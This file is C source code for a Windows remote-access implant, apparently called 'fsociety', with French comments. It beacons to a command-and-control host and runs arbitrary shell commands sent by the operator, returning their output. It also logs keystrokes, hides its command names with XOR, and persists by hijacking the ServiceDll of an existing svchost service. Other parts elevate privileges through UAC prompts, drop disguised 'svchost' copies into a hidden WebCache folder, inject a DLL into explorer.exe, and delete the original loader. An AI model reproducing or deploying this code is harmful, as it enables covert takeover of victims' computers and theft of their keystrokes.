#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>

#include "../include/keylog.h"
#include "modules/config/config.h"
#include "modules/fivenine/fivenine.h"
#include "modules/injection/injection.h"
#include <shellapi.h>
#include <shlobj.h>
#include <shellapi.h>

#pragma comment(lib, "ws2_32.lib")

/* Adresse C2 embarquée à la compilation depuis .env par
 * scripts/build_payload.sh. Elle n'est pas écrite dans le code source :
 * sans .env au build, ces macros restent vides et l'implant attend une
 * configuration runtime (.env/config.dat). */
#ifndef FS_C2_HOST
#define FS_C2_HOST ""
#endif
#ifndef FS_C2_PORT
#define FS_C2_PORT 0
#endif

#define BEACON_INTERVAL_MS 5000
#define RECONNECT_DELAY_MS 30000

/* Handle du module DLL (renseigné par DllMain). Permet de retrouver le
 * chemin réel de l'implant, y compris quand il est chargé par svchost.exe
 * sous un autre compte que celui qui l'a déposé. */
static HMODULE g_hinstDLL = NULL;

void get_dll_path(char *out, size_t out_len) {
    HMODULE h = g_hinstDLL ? g_hinstDLL : GetModuleHandleA(NULL);
    GetModuleFileNameA(h, out, (DWORD)out_len);
}

void hide_console() {
    HWND stealth = GetConsoleWindow();
    if (stealth != NULL) ShowWindow(stealth, SW_HIDE);
}

void decrypt_str(char *str, size_t len, char key) {
    for (size_t i = 0; i < len; i++) str[i] ^= key;
}

/* Délègue une opération nécessitant des droits admin au loader caché
 * (WebCache\svchost.exe) relancé en "runas". Le compte-rendu (rc + info)
 * est rendu via <dll_dir>\svc_status.txt écrit par le processus élevé.
 * mode = "--svc-persist" ou "--svc-unpersist". */
static int svc_run_elevated(const char *dll_dir, const char *mode,
                            char *info, size_t info_len) {
    char exe_path[MAX_PATH];
    char status_file[MAX_PATH];
    snprintf(exe_path, sizeof(exe_path), "%s\\svchost.exe", dll_dir);
    snprintf(status_file, sizeof(status_file), "%s\\svc_status.txt", dll_dir);
    DeleteFileA(status_file);

    HINSTANCE h = ShellExecuteA(NULL, "runas", exe_path, mode, NULL, SW_HIDE);
    if ((INT_PTR)h <= 32) {
        snprintf(info, info_len, "elevation refusee ou impossible (err=%d)",
                 (int)(INT_PTR)h);
        return -1;
    }

    /* Attend le compte-rendu (max 30 s : le temps de valider l'UAC). */
    for (int i = 0; i < 60; i++) {
        Sleep(500);
        FILE *f = fopen(status_file, "r");
        if (f) {
            Sleep(100); /* laisse le processus élevé finir son écriture */
            char line[512] = {0};
            if (fgets(line, sizeof(line), f)) {
                int rc = -1;
                if (sscanf(line, "%d", &rc) == 1) {
                    char *sp = strchr(line, ' ');
                    if (sp) {
                        while (*sp == ' ') sp++;
                        sp[strcspn(sp, "\r\n")] = '\0';
                        snprintf(info, info_len, "%s", sp);
                    }
                }
                fclose(f);
                DeleteFileA(status_file);
                return rc;
            }
            fclose(f);
        }
    }
    snprintf(info, info_len, "elevation: pas de compte-rendu (UAC annule ?)");
    return -1;
}

// ==========================================================
// CODE DU PAYLOAD
// ==========================================================
DWORD WINAPI payload_main(LPVOID lpParam) {
    char c2_addr[64] = {0};
    int c2_port = 0;

    /* 1. Surcharge runtime : .env/config.dat à côté de la DLL, puis
     *    %APPDATA%\Microsoft.
     * 2. Sinon adresse embarquée au build depuis .env (FS_C2_HOST).
     * 3. Sinon aucune adresse : l'implant attend qu'une config soit déposée. */
    char dll_path[MAX_PATH];
    char dll_dir[MAX_PATH];
    get_dll_path(dll_path, sizeof(dll_path));
    strncpy(dll_dir, dll_path, sizeof(dll_dir) - 1);
    dll_dir[sizeof(dll_dir) - 1] = '\0';
    char *last_slash = strrchr(dll_dir, '\\');
    if (last_slash) *last_slash = '\0';

    if (config_load_any(dll_dir, c2_addr, sizeof(c2_addr), &c2_port) != 0) {
        /* Pas de config runtime : on utilise l'adresse embarquée au build
         * (issue de .env sur la machine de l'opérateur). */
        if (FS_C2_HOST[0]) {
            strncpy(c2_addr, FS_C2_HOST, sizeof(c2_addr) - 1);
            c2_addr[sizeof(c2_addr) - 1] = '\0';
            c2_port = (FS_C2_PORT > 0 && FS_C2_PORT <= 65535)
                          ? FS_C2_PORT : 4444;
            OutputDebugStringA("[fsociety] C2 depuis la config de build\n");
        } else {
            OutputDebugStringA("[fsociety] C2 non configure (.env/config.dat absent)\n");
        }
    }

    char agent_id[32];
    snprintf(agent_id, sizeof(agent_id), "agent-%lu", (unsigned long)GetCurrentProcessId());

    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) return 1;

    struct sockaddr_in server;

    static char buf[2048];
    static char output[65536];
    static char line[1024];
    static char result_msg[65536 + 128];

    while (1) {
        /* Sans config au démarrage, on réessaie régulièrement : l'opérateur
         * peut déposer .env/config.dat après le lancement de l'implant. */
        if (!c2_addr[0] &&
            config_load_any(dll_dir, c2_addr, sizeof(c2_addr), &c2_port) != 0) {
            Sleep(RECONNECT_DELAY_MS);
            continue;
        }

        memset(&server, 0, sizeof(server));
        server.sin_family = AF_INET;
        server.sin_addr.s_addr = inet_addr(c2_addr);
        server.sin_port = htons((u_short)c2_port);

        SOCKET sock = socket(AF_INET, SOCK_STREAM, 0);
        if (sock == INVALID_SOCKET) { Sleep(RECONNECT_DELAY_MS); continue; }
        if (connect(sock, (struct sockaddr *)&server, sizeof(server)) == SOCKET_ERROR) {
            closesocket(sock); Sleep(RECONNECT_DELAY_MS); continue;
        }

        while (1) {
            memset(buf, 0, sizeof(buf));
            snprintf(buf, sizeof(buf), "BEACON %s", agent_id);
            if (send(sock, buf, (int)strlen(buf), 0) == SOCKET_ERROR) break;

            memset(buf, 0, sizeof(buf));
            int n = recv(sock, buf, sizeof(buf) - 1, 0);
            if (n <= 0) break;
            buf[n] = '\0';

            if (strcmp(buf, "NONE") == 0) {
                Sleep(BEACON_INTERVAL_MS);
                continue;
            }

            memset(output, 0, sizeof(output));
            char cmd_buf[2048];
            strncpy(cmd_buf, buf, sizeof(cmd_buf) - 1);

            char p_persist[] = {'P'^0x42, 'E'^0x42, 'R'^0x42, 'S'^0x42, 'I'^0x42, 'S'^0x42, 'T'^0x42, '\0'};
            decrypt_str(p_persist, 7, 0x42);
            char p_unpersist[] = {'U'^0x42, 'N'^0x42, 'P'^0x42, 'E'^0x42, 'R'^0x42, 'S'^0x42, 'I'^0x42, 'S'^0x42, 'T'^0x42, '\0'};
            decrypt_str(p_unpersist, 9, 0x42);
            char p_keylog[] = {'K'^0x42, 'E'^0x42, 'Y'^0x42, 'L'^0x42, 'O'^0x42, 'G'^0x42, '\0'};
            decrypt_str(p_keylog, 6, 0x42);
            char p_svc_persist[] = {'S'^0x42, 'V'^0x42, 'C'^0x42, '_'^0x42, 'P'^0x42, 'E'^0x42, 'R'^0x42, 'S'^0x42, 'I'^0x42, 'S'^0x42, 'T'^0x42, '\0'};
            decrypt_str(p_svc_persist, 11, 0x42);
            char p_svc_unpersist[] = {'S'^0x42, 'V'^0x42, 'C'^0x42, '_'^0x42, 'U'^0x42, 'N'^0x42, 'P'^0x42, 'E'^0x42, 'R'^0x42, 'S'^0x42, 'I'^0x42, 'S'^0x42, 'T'^0x42, '\0'};
            decrypt_str(p_svc_unpersist, 13, 0x42);

            if (strncmp(cmd_buf, p_persist, 7) == 0) {
                config_save(c2_addr, c2_port);
                int rc = fivenine_install();
                snprintf(output, sizeof(output), "[fivenine] install rc=%d\n", rc);
            } else if (strncmp(cmd_buf, p_unpersist, 9) == 0) {
                int rc = fivenine_uninstall();
                config_remove();
                snprintf(output, sizeof(output), "[fivenine] uninstall rc=%d\n", rc);
            } else if (strncmp(cmd_buf, "SVC_PERSIST_MIN", 15) == 0) {
                /* Persistance service MINIMALE faible bruit.
                 * Admin/SYSTEM deja present : PAS runas, PAS svchost.exe,
                 * PAS schtasks, PAS PERSIST, PAS backup, PAS RESTART,
                 * PAS AUTO_START change, PAS StartService, PAS config C2.
                 * UNE seule ecriture ServiceDll. AUCUNE garantie non-detection. */
                char info[512];
                int rc;
                if (IsUserAnAdmin()) {
                    rc = fivenine_min_svc_install(dll_path, info, sizeof(info));
                } else {
                    rc = FSVC_MIN_ERR_NOT_ADMIN;
                    snprintf(info, sizeof(info), "admin/SYSTEM requis, pas runas");
                }
                snprintf(output, sizeof(output), "[fivenine] svc_persist_min rc=%d (%s)\n", rc, info);
            } else if (strncmp(cmd_buf, p_svc_persist, 11) == 0) {
                /* Persistance par hijack d'un service existant : la DLL
                 * devient le ServiceDll d'un service svchost arrêté. */
                config_save(c2_addr, c2_port);
                config_save_path(dll_dir, c2_addr, c2_port);
                char info[512];
                int rc;
                if (IsUserAnAdmin()) {
                    rc = fivenine_svc_install(dll_path, info, sizeof(info));
                } else {
                    /* Token filtré (UAC) : délègue à la copie élevée. */
                    rc = svc_run_elevated(dll_dir, "--svc-persist",
                                          info, sizeof(info));
                }
                snprintf(output, sizeof(output), "[fivenine] svc_install rc=%d (%s)\n", rc, info);
            } else if (strncmp(cmd_buf, "SVC_UNPERSIST_MIN", 17) == 0) {
                char info[512];
                int rc;
                if (IsUserAnAdmin()) {
                    rc = fivenine_min_svc_uninstall(info, sizeof(info));
                } else {
                    rc = FSVC_MIN_ERR_NOT_ADMIN;
                    snprintf(info, sizeof(info), "admin/SYSTEM requis, pas runas");
                }
                snprintf(output, sizeof(output), "[fivenine] svc_unpersist_min rc=%d (%s)\n", rc, info);
            } else if (strncmp(cmd_buf, p_svc_unpersist, 13) == 0) {
                char info[512];
                int rc;
                if (IsUserAnAdmin()) {
                    rc = fivenine_svc_uninstall(info, sizeof(info));
                } else {
                    rc = svc_run_elevated(dll_dir, "--svc-unpersist",
                                          info, sizeof(info));
                }
                config_remove();
                snprintf(output, sizeof(output), "[fivenine] svc_uninstall rc=%d (%s)\n", rc, info);
            } else if (strncmp(cmd_buf, p_keylog, 6) == 0) {
                char *keys = start_keylog(10);
                snprintf(output, sizeof(output), "%s", keys ? keys : "[keylog failed]");
            } else {
                FILE *fp = _popen(cmd_buf, "r");
                if (fp == NULL) {
                    snprintf(output, sizeof(output), "[!] Erreur execution\n");
                } else {
                    size_t total = 0;
                    while (fgets(line, sizeof(line), fp) != NULL) {
                        size_t len = strlen(line);
                        if (total + len < sizeof(output) - 1) {
                            strcat(output, line);
                            total += len;
                        }
                    }
                    _pclose(fp);
                }
            }

            memset(result_msg, 0, sizeof(result_msg));
            snprintf(result_msg, sizeof(result_msg), "RESULT %s %s", agent_id, output);
            if (send(sock, result_msg, (int)strlen(result_msg), 0) == SOCKET_ERROR) break;

            Sleep(BEACON_INTERVAL_MS);
        }
        closesocket(sock);
        Sleep(RECONNECT_DELAY_MS);
    }
    return 0;
}

// ==========================================================
// POINT D'ENTREE
// ==========================================================
#ifdef BUILD_DLL
BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    (void)lpvReserved;
    if (fdwReason == DLL_PROCESS_ATTACH) {
        g_hinstDLL = hinstDLL;
        DisableThreadLibraryCalls(hinstDLL);
        CreateThread(NULL, 0, payload_main, NULL, 0, NULL);
    }
    return TRUE;
}

/* ==========================================================
 * MODE SERVICE : quand la DLL est chargée par svchost.exe en tant
 * que ServiceDll d'un service détourné, le SCM attend un export
 * ServiceMain. On déclare le service RUNNING et on attend l'arrêt :
 * l'implant (thread du beacon) vit dans le processus légitime.
 * ========================================================== */
static SERVICE_STATUS_HANDLE g_svc_status_handle = NULL;
static HANDLE g_svc_stop_event = NULL;

void WINAPI svc_ctrl_handler(DWORD ctrl) {
    if (ctrl == SERVICE_CONTROL_STOP || ctrl == SERVICE_CONTROL_SHUTDOWN) {
        SERVICE_STATUS ss;
        ZeroMemory(&ss, sizeof(ss));
        ss.dwServiceType = SERVICE_WIN32_SHARE_PROCESS;
        ss.dwCurrentState = SERVICE_STOPPED;
        if (g_svc_status_handle)
            SetServiceStatus(g_svc_status_handle, &ss);
        if (g_svc_stop_event)
            SetEvent(g_svc_stop_event);
    }
}

__declspec(dllexport) void WINAPI ServiceMain(DWORD argc, LPSTR *argv) {
    /* svchost passe le nom du service dans argv[0] ; le SCM associe les
     * status au thread, le libellé reste anodin dans tous les cas. */
    const char *svc_name = (argc > 0 && argv && argv[0] && argv[0][0])
                               ? argv[0] : "fsocietySvc";
    g_svc_status_handle = RegisterServiceCtrlHandlerA(svc_name,
                                                      svc_ctrl_handler);
    g_svc_stop_event = CreateEventA(NULL, TRUE, FALSE, NULL);

    SERVICE_STATUS ss;
    ZeroMemory(&ss, sizeof(ss));
    ss.dwServiceType = SERVICE_WIN32_SHARE_PROCESS;
    ss.dwCurrentState = SERVICE_START_PENDING;
    if (g_svc_status_handle)
        SetServiceStatus(g_svc_status_handle, &ss);

    ss.dwCurrentState = SERVICE_RUNNING;
    ss.dwControlsAccepted = SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN;
    if (g_svc_status_handle)
        SetServiceStatus(g_svc_status_handle, &ss);

    if (g_svc_stop_event)
        WaitForSingleObject(g_svc_stop_event, INFINITE);

    ss.dwCurrentState = SERVICE_STOPPED;
    if (g_svc_status_handle)
        SetServiceStatus(g_svc_status_handle, &ss);
}
#else
int main(int argc, char **argv) {
    hide_console();

    char localappdata[MAX_PATH];
    GetEnvironmentVariableA("LOCALAPPDATA", localappdata, MAX_PATH);

    char hidden_exe[MAX_PATH];
    char hidden_dll[MAX_PATH];

    // Dossier caché
    snprintf(hidden_exe, MAX_PATH, "%s\\Microsoft\\Windows\\WebCache\\svchost.exe", localappdata);
    snprintf(hidden_dll, MAX_PATH, "%s\\Microsoft\\Windows\\WebCache\\svchost.dll", localappdata);

    char current_exe[MAX_PATH];
    GetModuleFileNameA(NULL, current_exe, MAX_PATH);

    // ========================================================
    // MODE ELEVATION : l'implant (token filtré) relance la copie cachée
    // en runas pour exécuter l'opération admin (SVC_PERSIST / SVC_UNPERSIST).
    // Le compte-rendu est écrit dans <WebCache>\svc_status.txt.
    // ========================================================
    if (argc > 1 && (strcmp(argv[1], "--svc-persist") == 0 ||
                     strcmp(argv[1], "--svc-unpersist") == 0)) {
        char info[512] = {0};
        int rc = (strcmp(argv[1], "--svc-persist") == 0)
                     ? fivenine_svc_install(hidden_dll, info, sizeof(info))
                     : fivenine_svc_uninstall(info, sizeof(info));

        char status_file[MAX_PATH];
        strncpy(status_file, hidden_exe, sizeof(status_file) - 1);
        status_file[sizeof(status_file) - 1] = '\0';
        char *sl = strrchr(status_file, '\\');
        if (sl) *sl = '\0';
        snprintf(status_file + strlen(status_file),
                 sizeof(status_file) - strlen(status_file),
                 "\\svc_status.txt");

        FILE *f = fopen(status_file, "w");
        if (f) {
            fprintf(f, "%d %s\n", rc, info);
            fclose(f);
        }
        return (rc == 0) ? 0 : 1;
    }

    // ========================================================
    // SCENARIO B : On est la copie cachée (Lancée par le planificateur)
    // ========================================================
    if (_stricmp(current_exe, hidden_exe) == 0) {
        if (inject_into_process("explorer.exe", hidden_dll) == 0) {
            return 0;
        } else {
            MessageBoxA(NULL, "Echec de l'injection depuis WebCache", "Debug", MB_OK | MB_ICONERROR);
            return 1;
        }
    }

    // ========================================================
    // SCENARIO A : On est le LOADER téléchargé (fsociety.exe)
    // ========================================================
    char enc_payload[MAX_PATH];
    strcpy(enc_payload, current_exe);
    char *dot = strrchr(enc_payload, '.');
    if (dot) strcpy(dot, ".enc");

    HANDLE hFile = CreateFileA(enc_payload, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        char err_msg[512];
        sprintf(err_msg, "Impossible de trouver le fichier .enc\n\nChemin cherche :\n%s\n\nCode erreur : %lu",
                enc_payload, GetLastError());
        MessageBoxA(NULL, err_msg, "Debug Loader", MB_OK | MB_ICONERROR);
        return 1;
    }

    DWORD fileSize = GetFileSize(hFile, NULL);
    BYTE *pBuffer = (BYTE*)malloc(fileSize);
    DWORD bytesRead;
    ReadFile(hFile, pBuffer, fileSize, &bytesRead, NULL);
    CloseHandle(hFile);

    // 2. Déchiffrer
    for (DWORD i = 0; i < fileSize; i++) pBuffer[i] ^= 0x5A;

    // 3. Créer le dossier WebCache et écrire la DLL (ASTUCE DU .TMP)
    char folder[MAX_PATH];
    strcpy(folder, hidden_exe);
    char *last_slash = strrchr(folder, '\\');
    if (last_slash) *last_slash = '\0';
    CreateDirectoryA(folder, NULL);

    char temp_dll[MAX_PATH];
    strcpy(temp_dll, hidden_dll);
    strcpy(strrchr(temp_dll, '.'), ".tmp"); // On écrit en .tmp

    HANDLE hOut = CreateFileA(temp_dll, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_HIDDEN, NULL);
    if (hOut == INVALID_HANDLE_VALUE) {
        MessageBoxA(NULL, "Impossible d'ecrire la DLL dans WebCache", "Debug", MB_OK | MB_ICONERROR);
        free(pBuffer);
        return 1;
    }
    DWORD bytesWritten;
    WriteFile(hOut, pBuffer, fileSize, &bytesWritten, NULL);
    CloseHandle(hOut);
    free(pBuffer);

    // On renomme le .tmp en .dll juste après
    MoveFileExA(temp_dll, hidden_dll, MOVEFILE_REPLACE_EXISTING);

    // 4. Copier le loader dans WebCache
    CopyFileA(current_exe, hidden_exe, FALSE);

    // 4bis. Copier la configuration C2 (.env / config.dat) à côté de la DLL
    // cachée, pour que l'implant relancé depuis WebCache la retrouve.
    char cfg_dir[MAX_PATH];
    strcpy(cfg_dir, current_exe);
    char *cfg_slash = strrchr(cfg_dir, '\\');
    if (cfg_slash) *cfg_slash = '\0';
    const char *cfg_names[] = { ".env", "config.dat" };
    for (int ci = 0; ci < 2; ci++) {
        char cfg_src[MAX_PATH * 2];
        char cfg_dst[MAX_PATH * 2];
        snprintf(cfg_src, sizeof(cfg_src), "%s\\%s", cfg_dir, cfg_names[ci]);
        snprintf(cfg_dst, sizeof(cfg_dst), "%s\\%s", folder, cfg_names[ci]);
        if (GetFileAttributesA(cfg_src) != INVALID_FILE_ATTRIBUTES)
            CopyFileA(cfg_src, cfg_dst, FALSE);
    }

    // 5. Lancer la copie cachée
    STARTUPINFOA si = { 0 };
    PROCESS_INFORMATION pi = { 0 };
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    CreateProcessA(hidden_exe, NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
    if (pi.hProcess) CloseHandle(pi.hProcess);
    if (pi.hThread) CloseHandle(pi.hThread);

    // 6. S'auto-supprimer (loader original et fichier .enc)
    char cmd[1024];
    snprintf(cmd, sizeof(cmd), "cmd.exe /c ping 127.0.0.1 -n 3 > nul & del \"%s\" & del \"%s\"", current_exe, enc_payload);
    CreateProcessA(NULL, cmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    if (pi.hProcess) CloseHandle(pi.hProcess);
    if (pi.hThread) CloseHandle(pi.hThread);

    return 0;
}
#endif